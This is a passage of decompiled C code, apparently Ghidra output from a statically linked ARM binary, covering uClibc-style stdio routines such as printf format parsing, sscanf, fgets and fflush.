        }
        iVar19 = 0;
      }
      fputs_unlocked((char *)(uVar21 + iVar13),param_1);
      iVar6 = _charpad(param_1,0x30,iVar3);
      if (iVar6 != iVar3) {
        return -1;
      }
      if (local_2c[0] == (wchar_t *)0x0) {
        if ((sVar2 != 0) && (sVar7 = __stdio_fwrite(pcVar17,sVar2,param_1), sVar7 != sVar2)) {
          return -1;
        }
      }
      else {
        local_34.__count = 0;
        for (; sVar2 != 0; sVar2 = sVar2 - sVar7) {
          sVar7 = sVar2;
          if (0x7f < sVar2) {
            sVar7 = 0x80;
          }
          sVar8 = wcsrtombs(local_c8,local_2c,sVar7,&local_34);
          sVar7 = sVar8;
          if ((sVar8 != 0) && (sVar7 = __stdio_fwrite(local_c8,sVar8,param_1), sVar7 != sVar8)) {
            return -1;
          }
        }
      }
      iVar3 = _charpad(param_1,0x20,iVar19);
      param_2 = local_160;
      pcVar17 = local_160;
    } while (iVar3 == iVar19);
  }
  return -1;
}

// ---- _ppfs_init @ 00019ed8 ----

undefined4 _ppfs_init(undefined4 *param_1,char *param_2)

{
  undefined4 *puVar1;
  char *pcVar2;
  int iVar3;
  
  memset(param_1,0,0x98);
  *param_1 = param_2;
  param_1[6] = param_1[6] + -1;
  iVar3 = 9;
  puVar1 = param_1 + 10;
  do {
    iVar3 = iVar3 + -1;
    *puVar1 = 8;
    pcVar2 = param_2;
    puVar1 = puVar1 + 1;
  } while (iVar3 != 0);
  while( true ) {
    while( true ) {
      if (*pcVar2 == '\0') {
        *param_1 = param_2;
        return 0;
      }
      if ((*pcVar2 == '%') && (pcVar2 = pcVar2 + 1, *pcVar2 != '%')) break;
      pcVar2 = pcVar2 + 1;
    }
    *param_1 = pcVar2;
    iVar3 = _ppfs_parsespec(param_1);
    if (iVar3 < 0) break;
    pcVar2 = (char *)*param_1;
  }
  return 0xffffffff;
}

// ---- _ppfs_prepargs @ 00019f78 ----

void _ppfs_prepargs(int param_1,undefined4 param_2)

{
  int iVar1;
  
  iVar1 = *(int *)(param_1 + 0x18);
  *(undefined4 *)(param_1 + 0x4c) = param_2;
  if (0 < iVar1) {
    *(undefined4 *)(param_1 + 8) = 0;
    *(int *)(param_1 + 0x1c) = iVar1;
    *(undefined4 *)(param_1 + 0x18) = 0;
    *(undefined4 *)(param_1 + 4) = 0;
    _ppfs_setargs();
    *(int *)(param_1 + 0x18) = iVar1;
  }
  return;
}

// ---- _ppfs_setargs @ 00019fbc ----

void _ppfs_setargs(int param_1)

{
  int iVar1;
  undefined4 *puVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  int iVar5;
  undefined4 *puVar6;
  int iVar7;
  bool bVar8;
  
  if (*(int *)(param_1 + 0x18) == 0) {
    if (*(int *)(param_1 + 8) == -0x80000000) {
      uVar3 = **(undefined4 **)(param_1 + 0x4c);
      *(undefined4 **)(param_1 + 0x4c) = *(undefined4 **)(param_1 + 0x4c) + 1;
      *(undefined4 *)(param_1 + 8) = uVar3;
      *(undefined4 *)(param_1 + 0x50) = uVar3;
    }
    puVar6 = (undefined4 *)(param_1 + 0x50);
    if (*(int *)(param_1 + 4) == -0x80000000) {
      uVar3 = **(undefined4 **)(param_1 + 0x4c);
      *(undefined4 **)(param_1 + 0x4c) = *(undefined4 **)(param_1 + 0x4c) + 1;
      *(undefined4 *)(param_1 + 4) = uVar3;
      *(undefined4 *)(param_1 + 0x50) = uVar3;
    }
    iVar1 = DAT_0001a168;
    iVar7 = 0;
    while (iVar7 < *(int *)(param_1 + 0x1c)) {
      iVar5 = *(int *)(param_1 + iVar7 * 4 + 0x28);
      iVar7 = iVar7 + 1;
      if (iVar5 != 8) {
        puVar2 = *(undefined4 **)(param_1 + 0x4c);
        if (iVar5 < 9) {
          if (iVar5 == 2) goto LAB_0001a0b0;
          if (iVar5 < 3) {
            if (-1 < iVar5) goto LAB_0001a0b0;
          }
          else {
            bVar8 = iVar5 == 7;
LAB_0001a08c:
            if (bVar8) {
              puVar2 = (undefined4 *)(*(int *)(param_1 + 0x4c) + 7U & 0xfffffff8);
              uVar3 = *puVar2;
              uVar4 = puVar2[1];
              *(undefined4 **)(param_1 + 0x4c) = puVar2 + 2;
              *puVar6 = uVar3;
              puVar6[1] = uVar4;
              goto LAB_0001a0f4;
            }
          }
LAB_0001a0e4:
          *(undefined4 **)(param_1 + 0x4c) = puVar2 + 1;
          *puVar6 = *puVar2;
        }
        else {
          if (iVar5 != 0x400) {
            if (0x400 < iVar5) {
              if (iVar5 != 0x800) {
                bVar8 = iVar5 == iVar1;
                goto LAB_0001a08c;
              }
              puVar2 = (undefined4 *)((int)puVar2 + 7U & 0xfffffff8);
              uVar3 = *puVar2;
              uVar4 = puVar2[1];
              *(undefined4 **)(param_1 + 0x4c) = puVar2 + 2;
              *puVar6 = uVar3;
              puVar6[1] = uVar4;
              goto LAB_0001a0f4;
            }
            if ((iVar5 != 0x100) && (iVar5 != 0x200)) goto LAB_0001a0e4;
          }
LAB_0001a0b0:
          uVar3 = *puVar2;
          *(undefined4 **)(param_1 + 0x4c) = puVar2 + 1;
          *puVar6 = uVar3;
        }
LAB_0001a0f4:
        puVar6 = puVar6 + 2;
      }
    }
  }
  else {
    if (*(int *)(param_1 + 8) == -0x80000000) {
      *(undefined4 *)(param_1 + 8) =
           *(undefined4 *)(param_1 + (uint)*(byte *)(param_1 + 0x24) * 8 + 0x48);
    }
    if (*(int *)(param_1 + 4) == -0x80000000) {
      *(undefined4 *)(param_1 + 4) =
           *(undefined4 *)(param_1 + (uint)*(byte *)(param_1 + 0x25) * 8 + 0x48);
    }
  }
  if (*(int *)(param_1 + 8) < 0) {
    *(undefined4 *)(param_1 + 0x14) = 0x20;
    *(int *)(param_1 + 8) = -*(int *)(param_1 + 8);
    *(uint *)(param_1 + 0x10) = *(uint *)(param_1 + 0x10) & 0xfffffffe | 8;
  }
  return;
}

// ---- _promoted_size @ 0001a16c ----

undefined1 _promoted_size(int param_1)

{
  int iVar1;
  short *psVar2;
  
  iVar1 = DAT_0001a1b4 + 0x1a17c;
  psVar2 = (short *)(iVar1 + DAT_0001a1b8) + 0xc;
  do {
    psVar2 = psVar2 + -1;
    if (*psVar2 == param_1) break;
  } while ((short *)(iVar1 + DAT_0001a1b8) < psVar2);
  return *(undefined1 *)(iVar1 + DAT_0001a1bc + ((int)psVar2 - (iVar1 + DAT_0001a1b8) >> 1));
}

// ---- _ppfs_parsespec @ 0001a1c0 ----
int _ppfs_parsespec(int *param_1)

{
  byte bVar1;
  byte *pbVar2;
  uint uVar3;
  byte *pbVar4;
  uint uVar5;
  undefined1 *extraout_r2;
  undefined1 *extraout_r2_00;
  undefined1 *puVar6;
  int iVar7;
  int iVar8;
  uint uVar9;
  uint uVar10;
  byte *pbVar11;
  uint uVar12;
  uint uVar13;
  int iVar14;
  bool bVar15;
  byte local_70 [32];
  int local_50 [7];
  uint local_34 [3];
  undefined1 auStack_28 [4];
  
  iVar8 = DAT_0001a71c;
  uVar9 = param_1[4] & 0x80;
  local_50[1] = 8;
  local_34[0] = 0;
  local_34[1] = 0;
  local_50[0] = 8;
  iVar14 = DAT_0001a700 + 0x1a1f8;
  uVar12 = param_1[6];
  if (uVar9 == 0) {
    pbVar2 = (byte *)*param_1;
  }
  else {
    uVar3 = 0;
    do {
      iVar7 = *param_1 + uVar3 * 4;
      bVar1 = *(byte *)(iVar7 + -4);
      local_70[uVar3] = bVar1;
      uVar3 = uVar3 + 1;
      if ((uint)bVar1 != *(uint *)(iVar7 + -4)) {
        return -1;
      }
    } while ((bVar1 != 0) && (uVar3 < 0x20));
    local_70[0x1f] = 0;
    pbVar2 = local_70 + 1;
  }
  iVar7 = 0;
  uVar10 = 0;
  uVar3 = 0;
LAB_0001a274:
  pbVar4 = pbVar2;
  uVar5 = uVar10;
  pbVar11 = pbVar4;
  if (*pbVar4 == 0x2a) {
    local_50[-iVar7] = 0;
    pbVar11 = pbVar4 + 1;
  }
  while (uVar13 = (uint)*pbVar11,
        (*(ushort *)(uVar13 * 2 + *(int *)(iVar14 + DAT_0001a708)) & 8) != 0) {
    if ((DAT_0001a70c < (int)uVar5) && ((uVar5 != DAT_0001a710 || (0x37 < uVar13)))) {
      uVar5 = 0x7fffffff;
    }
    else {
      uVar5 = uVar5 * 10 + -0x30 + uVar13;
    }
    pbVar11 = pbVar11 + 1;
  }
  if (pbVar4[-1] == 0x25) {
    if (0 < (int)uVar5 && uVar13 == 0x24) {
      if (uVar12 == 0) {
        return -1;
      }
      if ((int)uVar12 < (int)uVar5) {
        uVar12 = uVar5;
      }
      local_34[2] = uVar5;
      pbVar2 = pbVar11 + 1;
LAB_0001a374:
      do {
        uVar5 = 1;
        pbVar11 = (byte *)(iVar14 + DAT_0001a704);
        while (pbVar4 = pbVar11 + 1, *pbVar2 != *pbVar11) {
          uVar5 = uVar5 << 1;
          pbVar11 = pbVar4;
          if (*pbVar4 == 0) {
            uVar9 = uVar9 & ~((uVar9 & 10) >> 1);
            uVar5 = uVar10;
            pbVar11 = pbVar2;
            if (pbVar2[-1] != 0x25) goto LAB_0001a274;
            goto LAB_0001a3bc;
          }
        }
        uVar9 = uVar9 | uVar5;
        pbVar2 = pbVar2 + 1;
      } while( true );
    }
    if ((int)uVar12 < 1) {
      pbVar2 = pbVar4;
      uVar12 = uVar10;
      if ((pbVar11 <= pbVar4) || (*pbVar4 == 0x30)) goto LAB_0001a374;
    }
    else if (uVar13 != 0x6d) {
      return -1;
    }
  }
LAB_0001a3bc:
  if (*pbVar4 == 0x2a) {
    if (uVar12 == 0) {
      if (pbVar4 + 1 != pbVar11) {
        return -1;
      }
    }
    else {
      if (*pbVar11 != 0x24) {
        return -1;
      }
      if ((int)uVar5 < 1) {
        return -1;
      }
      pbVar11 = pbVar11 + 1;
      local_34[-iVar7] = uVar5;
    }
    uVar5 = 0x80000000;
  }
  if (iVar7 != 0) goto LAB_0001a434;
  uVar3 = uVar5;
  if (*pbVar11 == 0x2e) {
    iVar7 = -1;
    pbVar2 = pbVar11 + 1;
    goto LAB_0001a274;
  }
  uVar5 = 0xffffffff;
LAB_0001a434:
  pbVar2 = (byte *)(iVar14 + DAT_0001a714);
  do {
    if (*pbVar11 == *pbVar2) {
      pbVar11 = pbVar11 + 1;
      break;
    }
    pbVar2 = pbVar2 + 1;
  } while (*pbVar2 != 0);
  if (((int)pbVar2 - (iVar14 + DAT_0001a714) < 2) && (*pbVar11 == *pbVar2)) {
    pbVar2 = pbVar2 + 9;
    pbVar11 = pbVar11 + 1;
  }
  uVar10 = (uint)pbVar2[9] << 8;
  if (*pbVar11 == 0) {
    return -1;
  }
  pbVar2 = (byte *)(iVar14 + DAT_0001a718);
  while (*pbVar2 != *pbVar11) {
    pbVar2 = pbVar2 + 1;
    if (*pbVar2 == 0) goto LAB_0001a530;
  }
  iVar7 = (int)pbVar2 - (iVar14 + DAT_0001a718);
  if ((0x11 < iVar7) && ((uVar10 & 0x400) != 0)) {
    iVar7 = iVar7 + -2;
  }
  param_1[8] = iVar7;
  pbVar2 = (byte *)(iVar14 + iVar8 + -1);
  do {
    pbVar2 = pbVar2 + 1;
  } while ((int)(uint)*pbVar2 < iVar7);
  iVar8 = ((int)pbVar2 - (iVar14 + DAT_0001a71c)) * 2;
  pbVar2 = (byte *)(iVar14 + DAT_0001a718);
  local_50[2] = ((int)*(short *)(iVar8 + iVar14 + DAT_0001a720) | uVar10) &
                (int)*(short *)(iVar8 + iVar14 + DAT_0001a724);
LAB_0001a530:
  bVar1 = *pbVar11;
  if ((uVar9 & 4) == 0) {
    iVar8 = 0x20;
  }
  else {
    iVar8 = 0x30;
  }
  param_1[5] = iVar8;
  param_1[3] = (uint)bVar1;
  param_1[1] = uVar5;
  param_1[2] = uVar3;
  param_1[4] = uVar10 & 0xf00 | uVar9 & 0xfffffffb;
  param_1[7] = 1;
  if (*pbVar2 == 0) {
    if (*pbVar11 == 0x6d) {
      param_1[8] = 0x14;
      param_1[7] = 0;
    }
    else {
      pbVar4 = *(byte **)(iVar14 + DAT_0001a728);
      param_1[8] = 0x15;
      pbVar2 = pbVar4;
      while (*pbVar2 != *pbVar11) {
        pbVar2 = pbVar2 + 1;
        if (pbVar4 + 10 <= pbVar2) {
          return -1;
        }
      }
      iVar8 = (**(code **)(iVar14 + DAT_0001a72c + ((int)pbVar2 - (int)pbVar4) * 4))
                        (param_1 + 1,5,local_50 + 2);
      param_1[7] = iVar8;
      if (5 < iVar8) {
        return -1;
      }
    }
  }
  if ((int)uVar12 < 1) {
    *(undefined1 *)((int)param_1 + 0x26) = 1;
    memcpy(param_1 + 10,local_50 + 2,param_1[7] << 2);
    puVar6 = extraout_r2_00;
    goto LAB_0001a6bc;
  }
  iVar8 = 0;
  do {
    if (iVar8 < 3) {
      uVar9 = (uint)(byte)local_34[iVar8];
      *(byte *)((int)param_1 + iVar8 + 0x24) = (byte)local_34[iVar8];
    }
    else {
      uVar9 = (local_34[2] - 2) + iVar8;
    }
    if (((int)uVar12 < (int)uVar9) && (uVar12 = uVar9, 9 < (int)uVar9)) {
      return -1;
    }
    puVar6 = auStack_28;
    iVar14 = local_50[iVar8];
    if (iVar14 != 8) {
      if (param_1[uVar9 + 9] != iVar14 && param_1[uVar9 + 9] != 8) {
        iVar7 = _promoted_size();
        iVar14 = _promoted_size(iVar14);
        puVar6 = extraout_r2;
        if (iVar14 < iVar7) goto LAB_0001a688;
      }
      param_1[uVar9 + 9] = local_50[iVar8];
    }
LAB_0001a688:
    iVar8 = iVar8 + 1;
    if (param_1[7] + 2 <= iVar8) {
LAB_0001a6bc:
      bVar15 = (param_1[4] & 0x80U) != 0;
      if (bVar15) {
        puVar6 = (undefined1 *)(*param_1 + ((int)pbVar11 - (int)local_70) * 4);
      }
      else {
        *param_1 = (int)(pbVar11 + 1);
      }
      param_1[6] = uVar12;
      if (bVar15) {
        *param_1 = (int)puVar6;
        return param_1[7] + 2;
      }
      return param_1[7] + 2;
    }
  } while( true );
}

// ---- sscanf @ 0001a730 ----

int sscanf(char *__s,char *__format,...)

{
  int iVar1;
  undefined4 in_r2;
  undefined4 in_r3;
  undefined4 uStack_8;
  undefined4 uStack_4;
  
  uStack_8 = in_r2;
  uStack_4 = in_r3;
  iVar1 = vsscanf(__s,__format,&uStack_8);
  return iVar1;
}

// ---- vsscanf @ 0001a760 ----

int vsscanf(char *__s,char *__format,__gnuc_va_list __arg)

{
  size_t sVar1;
  int iVar2;
  int *piVar3;
  undefined2 local_60;
  undefined1 local_5e;
  char *local_5c;
  char *local_58;
  char *local_54;
  char *local_50;
  char *local_4c;
  char *local_48;
  char *local_44;
  char *local_40;
  char *local_34;
  _IO_FILE *local_2c;
  int local_28;
  _IO_lock_t *p_Stack_24;
  int iStack_20;
  int local_1c;
  _IO_lock_t *p_Stack_18;
  int iStack_14;
  
  piVar3 = (int *)(DAT_0001a800 + 0x1a774 + DAT_0001a804);
  local_28 = *piVar3;
  p_Stack_24 = (_IO_lock_t *)piVar3[1];
  iStack_20 = piVar3[2];
  local_5c = (char *)0xfffffffe;
  local_2c = (_IO_FILE *)0x1;
  local_60 = 0xa1;
  local_40 = (char *)0x0;
  local_5e = 0;
  local_34 = (char *)0x0;
  local_58 = __s;
  local_50 = __s;
  local_1c = local_28;
  p_Stack_18 = p_Stack_24;
  iStack_14 = iStack_20;
  sVar1 = strlen(__s);
  local_54 = __s + sVar1;
  local_4c = local_54;
  local_48 = local_54;
  local_44 = __s;
  iVar2 = vfscanf((FILE *)&local_60,__format,__arg);
  return iVar2;
}

// ---- fgets @ 0001a808 ----

char * fgets(char *__s,int __n,FILE *__stream)

{
  int iVar1;
  char *pcVar2;
  undefined4 uVar3;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int extraout_r2;
  int *extraout_r2_00;
  int *piVar4;
  int *extraout_r2_01;
  int iVar5;
  uint uVar6;
  uint uVar7;
  _IO_FILE *p_Var8;
  bool bVar9;
  
  p_Var8 = __stream->_chain;
  if (p_Var8 == (_IO_FILE *)0x0) {
    iVar1 = __aeabi_read_tp();
    if (*(int *)(extraout_r2 + 0x40) != iVar1 + -0x490) {
      uVar3 = 1;
      piVar4 = (int *)(extraout_r2 + 0x38);
      do {
        iVar5 = *piVar4;
        bVar9 = true;
        if (iVar5 != 0) goto LAB_0001a86c;
        (*(code *)&SUB_ffff0fc0)(0,uVar3);
        uVar3 = extraout_r1;
        piVar4 = extraout_r2_00;
      } while (!bVar9);
      iVar5 = 0;
LAB_0001a86c:
      if (iVar5 != 0) {
        __lll_lock_wait_private((int *)(extraout_r2 + 0x38));
      }
      __stream->_old_offset = iVar1 + -0x490;
    }
    __stream->_flags2 = __stream->_flags2 + 1;
  }
  pcVar2 = fgets_unlocked(__s,__n,__stream);
  if ((p_Var8 == (_IO_FILE *)0x0) &&
     (iVar1 = __stream->_flags2 + -1, __stream->_flags2 = iVar1, iVar1 == 0)) {
    __stream->_old_offset = 0;
    do {
      uVar7 = __stream->_fileno;
      uVar3 = 0;
      piVar4 = &__stream->_fileno;
      do {
        uVar6 = *piVar4;
        bVar9 = uVar7 <= uVar6;
        if (uVar6 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar3);
        uVar3 = extraout_r1_00;
        piVar4 = extraout_r2_01;
        uVar6 = uVar7;
      } while (!bVar9);
    } while (uVar6 != uVar7);
    if (1 < (int)uVar6) {
      software_interrupt(0);
    }
  }
  return pcVar2;
}

// ---- _stdio_openlist_dec_use @ 0001a924 ----

uint * _stdio_openlist_dec_use(void)

{
  ushort uVar1;
  ushort *puVar2;
  int iVar3;
  uint *puVar4;
  uint *puVar5;
  undefined4 uVar6;
  undefined4 extraout_r1;
  undefined4 extraout_r1_00;
  int *extraout_r2;
  int *extraout_r2_00;
  ushort *puVar7;
  ushort *__ptr;
  uint *extraout_r2_01;
  uint *puVar8;
  uint *extraout_r2_02;
  int iVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  ushort *puVar13;
  int *piVar14;
  int *piVar15;
  bool bVar16;
  ulonglong uVar17;
  
  iVar12 = DAT_0001abb8 + 0x1a938;
  piVar14 = *(int **)(iVar12 + DAT_0001abbc);
  iVar3 = __aeabi_read_tp();
  iVar3 = iVar3 + -0x490;
  if (piVar14[2] != iVar3) {
    uVar6 = 1;
    piVar15 = piVar14;
    do {
      iVar9 = *piVar15;
      bVar16 = true;
      if (iVar9 != 0) goto LAB_0001a980;
      (*(code *)&SUB_ffff0fc0)(0,uVar6);
      uVar6 = extraout_r1;
      piVar15 = extraout_r2;
    } while (!bVar16);
    iVar9 = 0;
LAB_0001a980:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar14);
    }
    piVar14[2] = iVar3;
  }
  iVar9 = **(int **)(iVar12 + DAT_0001abc0);
  *(int *)(*(int *)(iVar12 + DAT_0001abbc) + 4) = *(int *)(*(int *)(iVar12 + DAT_0001abbc) + 4) + 1;
  if ((iVar9 == 1) && (0 < **(int **)(iVar12 + DAT_0001abc4))) {
    piVar15 = *(int **)(iVar12 + DAT_0001abc8);
    piVar14 = piVar15;
    if (piVar15[2] != iVar3) {
      do {
        iVar9 = *piVar14;
        bVar16 = true;
        if (iVar9 != 0) goto LAB_0001aa0c;
        (*(code *)&SUB_ffff0fc0)(0);
        piVar14 = extraout_r2_00;
      } while (!bVar16);
      iVar9 = 0;
LAB_0001aa0c:
      if (iVar9 != 0) {
        __lll_lock_wait_private(piVar15);
      }
      piVar15[2] = iVar3;
    }
    iVar3 = DAT_0001abcc;
    puVar7 = (ushort *)**(undefined4 **)(iVar12 + DAT_0001abcc);
    *(int *)(*(int *)(iVar12 + DAT_0001abc8) + 4) =
         *(int *)(*(int *)(iVar12 + DAT_0001abc8) + 4) + 1;
    puVar2 = (ushort *)0x0;
    while (puVar13 = puVar2, __ptr = puVar7, __ptr != (ushort *)0x0) {
      puVar7 = *(ushort **)(__ptr + 0x10);
      puVar2 = __ptr;
      if ((*__ptr & DAT_0001abd0) == 0x30) {
        if (puVar13 == (ushort *)0x0) {
          **(undefined4 **)(iVar12 + iVar3) = puVar7;
        }
        uVar1 = *__ptr;
        if (puVar13 != (ushort *)0x0) {
          *(ushort **)(puVar13 + 0x10) = puVar7;
        }
        puVar2 = puVar13;
        if ((uVar1 & 0x2000) != 0) {
          free(__ptr);
        }
      }
    }
    puVar4 = *(uint **)(iVar12 + DAT_0001abc8);
    uVar10 = puVar4[1];
    puVar4[1] = uVar10 - 1;
    if (uVar10 - 1 == 0) {
      puVar4[2] = 0;
      do {
        uVar10 = *puVar4;
        uVar6 = 0;
        puVar5 = puVar4;
        do {
          uVar11 = *puVar5;
          bVar16 = uVar10 <= uVar11;
          if (uVar11 != uVar10) break;
          (*(code *)&SUB_ffff0fc0)(uVar10,uVar6);
          uVar6 = extraout_r1_00;
          puVar5 = extraout_r2_01;
          uVar11 = uVar10;
        } while (!bVar16);
      } while (uVar11 != uVar10);
      if (1 < (int)uVar11) {
        software_interrupt(0);
      }
    }
    **(undefined4 **)(iVar12 + DAT_0001abc4) = 0;
  }
  puVar5 = *(uint **)(iVar12 + DAT_0001abbc);
  uVar10 = puVar5[1];
  **(int **)(iVar12 + DAT_0001abc0) = **(int **)(iVar12 + DAT_0001abc0) + -1;
  puVar5[1] = uVar10 - 1;
  puVar4 = puVar5;
  if (uVar10 - 1 == 0) {
    puVar5[2] = 0;
    do {
      uVar10 = *puVar5;
      uVar17 = ZEXT48(puVar4);
      puVar8 = puVar5;
      do {
        puVar4 = (uint *)uVar17;
        uVar11 = *puVar8;
        bVar16 = uVar10 <= uVar11;
        if (uVar11 != uVar10) break;
        uVar17 = (*(code *)&SUB_ffff0fc0)(uVar10,(int)(uVar17 >> 0x20));
        puVar4 = (uint *)uVar17;
        puVar8 = extraout_r2_02;
        uVar11 = uVar10;
      } while (!bVar16);
    } while (uVar11 != uVar10);
    if (1 < (int)uVar11) {
      software_interrupt(0);
      puVar4 = puVar5;
    }
  }
  return puVar4;
}

// ---- fflush_unlocked @ 0001abd4 ----

int fflush_unlocked(FILE *__stream)

{
  ushort uVar1;
  int iVar2;
  uint *puVar3;
  undefined4 uVar4;
  undefined4 extraout_r1;
  uint uVar5;
  undefined4 extraout_r1_00;
  undefined4 extraout_r1_01;
  uint extraout_r1_02;
  uint extraout_r1_03;
  uint extraout_r1_04;
  uint extraout_r1_05;
  int *extraout_r2;
  uint *extraout_r2_00;
  int *piVar6;
  int *extraout_r2_01;
  uint *puVar7;
  uint *extraout_r2_02;
  ushort *puVar8;
  ushort *extraout_r2_03;
  uint *extraout_r2_04;
  int iVar9;
  uint uVar10;
  uint uVar11;
  int iVar12;
  int *piVar13;
  ushort *puVar14;
  int iVar15;
  int iVar16;
  bool bVar17;
  undefined8 uVar18;
  
  iVar15 = DAT_0001af68 + 0x1abe8;
  if (__stream == *(FILE **)(iVar15 + DAT_0001af6c)) {
    uVar1 = 0;
  }
  else {
    uVar1 = 0x100;
    if (__stream != (FILE *)0x0) {
      uVar1 = (ushort)__stream->_flags;
      if ((uVar1 & 0x40) == 0) {
        return uVar1 & 0x40;
      }
      iVar15 = __stdio_wcommit();
      if (iVar15 != 0) {
        return -1;
      }
      *(ushort *)&__stream->_flags = (ushort)__stream->_flags & 0xffbf;
      __stream->_IO_buf_base = __stream->_IO_read_end;
      return 0;
    }
  }
  piVar13 = *(int **)(iVar15 + DAT_0001af70);
  iVar2 = __aeabi_read_tp();
  iVar2 = iVar2 + -0x490;
  if (piVar13[2] != iVar2) {
    uVar4 = 1;
    piVar6 = piVar13;
    do {
      iVar9 = *piVar6;
      bVar17 = true;
      if (iVar9 != 0) goto LAB_0001ac5c;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1;
      piVar6 = extraout_r2;
    } while (!bVar17);
    iVar9 = 0;
LAB_0001ac5c:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar13);
    }
    piVar13[2] = iVar2;
  }
  puVar3 = *(uint **)(iVar15 + DAT_0001af70);
  uVar5 = puVar3[1];
  **(int **)(iVar15 + DAT_0001af74) = **(int **)(iVar15 + DAT_0001af74) + 1;
  if (uVar5 == 0) {
    puVar3[2] = 0;
    do {
      uVar5 = *puVar3;
      uVar4 = 0;
      puVar7 = puVar3;
      do {
        uVar10 = *puVar7;
        bVar17 = uVar5 <= uVar10;
        if (uVar10 != uVar5) break;
        (*(code *)&SUB_ffff0fc0)(uVar5,uVar4);
        uVar4 = extraout_r1_00;
        puVar7 = extraout_r2_00;
        uVar10 = uVar5;
      } while (!bVar17);
    } while (uVar10 != uVar5);
    if (1 < (int)uVar10) {
      software_interrupt(0);
    }
  }
  piVar13 = *(int **)(iVar15 + DAT_0001af78);
  if (piVar13[2] != iVar2) {
    uVar4 = 1;
    piVar6 = piVar13;
    do {
      iVar9 = *piVar6;
      bVar17 = true;
      if (iVar9 != 0) goto LAB_0001ad38;
      (*(code *)&SUB_ffff0fc0)(0,uVar4);
      uVar4 = extraout_r1_01;
      piVar6 = extraout_r2_01;
    } while (!bVar17);
    iVar9 = 0;
LAB_0001ad38:
    if (iVar9 != 0) {
      __lll_lock_wait_private(piVar13);
    }
    piVar13[2] = iVar2;
  }
  puVar3 = *(uint **)(iVar15 + DAT_0001af78);
  uVar5 = puVar3[1];
  puVar14 = (ushort *)**(undefined4 **)(iVar15 + DAT_0001af6c);
  if (uVar5 == 0) {
    puVar3[2] = 0;
    do {
      uVar10 = *puVar3;
      uVar5 = 0;
      puVar7 = puVar3;
      do {
        uVar11 = *puVar7;
        bVar17 = uVar10 <= uVar11;
        if (uVar11 != uVar10) break;
        (*(code *)&SUB_ffff0fc0)(uVar10,uVar5);
        uVar5 = extraout_r1_02;
        puVar7 = extraout_r2_02;
        uVar11 = uVar10;
      } while (!bVar17);
    } while (uVar11 != uVar10);
    if (1 < (int)uVar11) {
      uVar5 = uVar5 + 0x81;
      software_interrupt(0);
    }
  }
  iVar9 = DAT_0001af7c;
  iVar16 = 0;
  do {
    if (puVar14 == (ushort *)0x0) {
      _stdio_openlist_dec_use();
      return iVar16;
    }
    if ((*puVar14 & 0x40) != 0) {
      if (**(int **)(iVar15 + iVar9) != 2) {
        if (*(int *)(puVar14 + 0x20) != iVar2) {
          uVar5 = 1;
          puVar8 = puVar14 + 0x1c;
          do {
            iVar12 = *(int *)puVar8;
            bVar17 = true;
            if (iVar12 != 0) goto LAB_0001ae34;
            (*(code *)&SUB_ffff0fc0)(0,uVar5);
            uVar5 = extraout_r1_03;
            puVar8 = extraout_r2_03;
          } while (!bVar17);
          iVar12 = 0;
LAB_0001ae34:
          if (iVar12 != 0) {
            __lll_lock_wait_private(puVar14 + 0x1c);
            uVar5 = extraout_r1_04;
          }
          *(int *)(puVar14 + 0x20) = iVar2;
        }
        *(int *)(puVar14 + 0x1e) = *(int *)(puVar14 + 0x1e) + 1;
      }
      if ((((uVar1 | *puVar14) ^ 0x140) & 0x340) == 0) {
        uVar18 = __stdio_wcommit(puVar14,uVar5);
        uVar5 = (uint)((ulonglong)uVar18 >> 0x20);
        if ((int)uVar18 == 0) {
          *(undefined4 *)(puVar14 + 0xe) = *(undefined4 *)(puVar14 + 4);
          *puVar14 = *puVar14 & 0xffbf;
        }
        else {
          iVar16 = -1;
        }
      }
      if ((**(int **)(iVar15 + iVar9) != 2) &&
         (iVar12 = *(int *)(puVar14 + 0x1e), *(int *)(puVar14 + 0x1e) = iVar12 + -1,
         iVar12 + -1 == 0)) {
        puVar14[0x20] = 0;
        puVar14[0x21] = 0;
        do {
          uVar10 = *(uint *)(puVar14 + 0x1c);
          uVar5 = 0;
          puVar3 = (uint *)(puVar14 + 0x1c);
          do {
            uVar11 = *puVar3;
            bVar17 = uVar10 <= uVar11;
            if (uVar11 != uVar10) break;
            (*(code *)&SUB_ffff0fc0)(uVar10);
            uVar5 = extraout_r1_05;
            puVar3 = extraout_r2_04;
            uVar11 = uVar10;
          } while (!bVar17);
        } while (uVar11 != uVar10);
        if (1 < (int)uVar11) {
          uVar5 = uVar5 + 0x81;
          software_interrupt(0);
        }
      }
    }
    puVar14 = *(ushort **)(puVar14 + 0x10);
  } while( true );
}

// ---- fgets_unlocked @ 0001af80 ----

char * fgets_unlocked(char *__s,int __n,FILE *__stream)

{
  uint uVar1;
  byte *pbVar2;
  uint uVar3;
  byte *pbVar4;
  
  pbVar4 = (byte *)__s;
  if (0 < __n) {
    do {
      __n = __n + -1;
      if (__n == 0) break;
      pbVar2 = (byte *)__stream->_IO_write_base;
      if (pbVar2 < __stream->_IO_write_end) {
        uVar3 = (uint)*pbVar2;
        *pbVar4 = *pbVar2;
        __stream->_IO_write_base = (char *)(pbVar2 + 1);
      }
      else {
        uVar1 = fgetc_unlocked(__stream);
        uVar3 = uVar1 & 0xff;
        if (uVar1 == 0xffffffff) {
          if ((__stream->_flags & 8) != 0) {
            return (char *)0x0;
          }
          break;
        }
        *pbVar4 = (byte)uVar1;
      }
      pbVar4 = pbVar4 + 1;
    } while (uVar3 != 10);
    if (__s < pbVar4) {
      *pbVar4 = 0;
      return __s;
    }
  }
  return (char *)0x0;
}

// ---- fputs_unlocked @ 0001b020 ----

int fputs_unlocked(char *__s,FILE *__stream)

{
  size_t __n;
  size_t sVar1;
  
  __n = strlen(__s);
  sVar1 = fwrite_unlocked(__s,1,__n,__stream);
  if (sVar1 != __n) {
    sVar1 = 0xffffffff;
  }
  return sVar1;
}

// ---- fwrite_unlocked @ 0001b058 ----

size_t fwrite_unlocked(void *__ptr,size_t __size,size_t __n,FILE *__stream)

{
  int iVar1;
  undefined4 uVar2;
  size_t sVar3;
  int extraout_r2;
  undefined8 uVar4;
  
